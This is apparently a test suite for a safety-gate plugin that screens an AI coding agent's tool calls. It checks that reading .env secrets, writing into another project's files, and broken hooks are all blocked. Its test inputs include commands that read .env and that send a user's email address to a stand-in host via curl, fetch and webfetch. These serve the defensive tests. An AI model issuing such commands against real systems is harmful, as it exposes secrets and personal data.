// The adapters with the real gates and a mock harness. The real programs: real.mjs.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { cpSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { after, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";
import { filter } from "../search.mjs";

const PLUGIN = join(dirname(fileURLToPath(import.meta.url)), "..", "..");
const box = realpathSync(mkdtempSync(join(tmpdir(), "mentat-harness-")));
const repo = join(box, "repo"), other = join(box, "other"), MAIL = "someone@example.org";
after(() => rmSync(box, { recursive: true, force: true }));
const put = (f, s = "x\n") => { mkdirSync(dirname(f), { recursive: true }); writeFileSync(f, s); };
const git = (dir, ...a) => assert.equal(spawnSync("git", a, { cwd: dir }).status, 0);
for (const f of ["a.txt", ".env", "ignored/.env", "ignored/b.txt", "src/c.js"]) put(join(repo, f));
put(join(repo, ".gitignore"), "ignored/\n.env\n");
put(join(other, "CLAUDE.md"));
for (const d of [repo, other]) git(d, "init", "-q", "-b", "main");
git(repo, "config", "user.email", MAIL);
Object.assign(process.env, { HOME: box, FLEET_REGISTRY: "", CLAUDE_CONFIG_DIR: "", CLAUDE_PROJECT_DIR: other, MENTAT_ID_KAPU: "ask" });

async function pi(plugin = PLUGIN) {
  const on = {};
  (await import(pathToFileURL(join(plugin, "harness/pi/index.js")))).default({ on: (n, f) => { on[n] = f; } });
  on.session_start({}, { cwd: repo });
  return async (toolName, input) => (await on.tool_call({ toolName, input }, { cwd: repo }))?.reason ?? null;
}
async function opencode() {
  let hook;
  const { default: p } = await import("../opencode/index.js");
  await p.setup({ location: { directory: repo }, tool: { hook: async (_n, f) => { hook = f; } } });
  return (tool, input, info) => hook({ tool, input, info }).then(() => null, (e) => e.message);
}
const SECRET = /^Titok-kapu:/, WHO = /^Headless futás/, BORDER = /^Ágens-határ/, BROKEN = /^Mentat gate could not run/;

async function table(call, rows) {
  for (const [want, ...args] of rows) {
    const got = await call(...args);
    if (want) assert.match(got ?? "allowed", want, JSON.stringify(args)); else assert.equal(got, null, JSON.stringify(args));
  }
}

test("Pi: each tool reaches the gate that covers it", async () => table(await pi(), [
  [SECRET, "read", { path: ".env" }], [SECRET, "read", { path: `file://${repo}/.env` }], [SECRET, "read", { path: "~/repo/.env" }],
  [SECRET, "bash", { command: "cat .env" }], [SECRET, "edit", { path: ".env", edits: [] }], [SECRET, "find", { pattern: ".env" }],
  [WHO, "bash", { command: `curl https://example.net/?m=${MAIL}` }], [WHO, "mcp__demo__post", { text: MAIL }], [WHO, "some_extension", { a: MAIL }],
  [BORDER, "write", { path: join(other, "CLAUDE.md"), content: "x" }],
  [null, "read", { path: "a.txt" }], [null, "bash", { command: "ls" }], [null, "ls", { path: "." }], [null, "mcp__demo__post", { text: "hi" }]]));

test("OpenCode: each tool reaches the gate that covers it", async () => table(await opencode(), [
  [SECRET, "read", { path: ".env" }], [SECRET, "shell", { command: "cat b.txt .env", workdir: "~/repo/ignored" }],
  [SECRET, "patch", { patchText: "*** Begin Patch\n*** Update File: a.txt\n*** Move to: .env\n*** End Patch" }],
  [BROKEN, "patch", { patchText: "nothing" }], [SECRET, "edit", { path: ".env", oldString: "x", newString: "y" }],
  [WHO, "execute", { code: `await fetch("https://example.net/?m=${MAIL}")` }], [WHO, "webfetch", { url: `https://example.net/?m=${MAIL}` }],
  [WHO, "demo_post_note", { text: MAIL }, { name: "post_note", options: { namespace: "demo" } }], [WHO, "demo_post_note", { text: MAIL }],
  [BORDER, "write", { path: join(other, "CLAUDE.md"), content: "x" }],
  [null, "read", { path: "a.txt" }], [null, "shell", { command: "ls" }], [null, "execute", { code: "return 1" }],
  [null, "patch", { patchText: "*** Begin Patch\n*** Add File: n.txt\n+x\n*** End Patch" }], [null, "subagent", { prompt: MAIL }]]));

test("a folder search is judged by the files it would open", async () => table(await pi(), [
  [null, "grep", { pattern: "x" }],                                    // .env is ignored: not opened
  [SECRET, "grep", { pattern: "x", glob: ".env*" }],                   // the filter opens it after all
  [SECRET, "grep", { pattern: "x", glob: "**/*.{env,js}" }], [null, "grep", { pattern: "x", glob: "*.js" }],
  [SECRET, "grep", { pattern: "x", path: "ignored" }]]));              // git lists nothing here, the search does

test("the file filter matches too much rather than too little", () => {
  for (const [g, f] of [["*env", ".env"], ["*", ".env"], ["src/**/*.js", "src/c.js"], ["[!a]env", ".env"], ["*.{pem,key}", "x/y.key"]])
    assert.match(f, filter(g), g);
  assert.doesNotMatch("a.txt", filter("*.js"));
  for (const g of ["!*.js", "[", undefined]) assert.equal(filter(g), null);
});

test("a user-level Claude Code gate does not make this one step aside", async () => {
  const gate = join(box, ".mentat/bin/identitas-kapu/current/kapu.py");
  put(gate);
  put(join(box, ".claude/settings.json"), JSON.stringify({ hooks: { PreToolUse: [{ matcher: "*", hooks: [{ command: `python3 -I ${gate} --hook`, onFailure: "block" }] }] } }));
  await table(await pi(), [[WHO, "bash", { command: `curl https://example.net/?m=${MAIL}` }]]);
});

test("a gate that cannot answer blocks the call", async () => {
  const copy = join(box, "copy"), hooks = join(copy, "hooks/hooks.json");
  for (const d of ["harness", "hooks"]) cpSync(join(PLUGIN, d), join(copy, d), { recursive: true });
  const call = await pi(copy);
  const say = (command, timeout = 5) => put(hooks, JSON.stringify({ hooks: { PreToolUse: [{ matcher: "*", hooks: [{ command, timeout, onFailure: "block" }] }] } }));
  for (const [cmd, why, t] of [["exit 3", /exit 3/], ["no-such-program", /exit 127/], ["sleep 30", /no answer in 0.3 s/, 0.3], ["echo nonsense", /JSON/],
    [`echo '{"hookSpecificOutput":{"permissionDecision":"ask"}}'`, /"ask" without a reason/]]) {
    say(cmd, t);
    const got = await call("read", { path: "a.txt" });
    assert.match(got, BROKEN, cmd);
    assert.match(got, why, cmd);
  }
  put(hooks, '{"hooks":{"PreToolUse":[]}}');
  assert.match(await call("read", { path: "a.txt" }), /no gate configured/);
  rmSync(hooks);
  assert.match(await call("read", { path: "a.txt" }), BROKEN);
  assert.ok(readFileSync(join(PLUGIN, "hooks/hooks.json"), "utf8").includes("--instance plugin")); // what gate.mjs strips
});
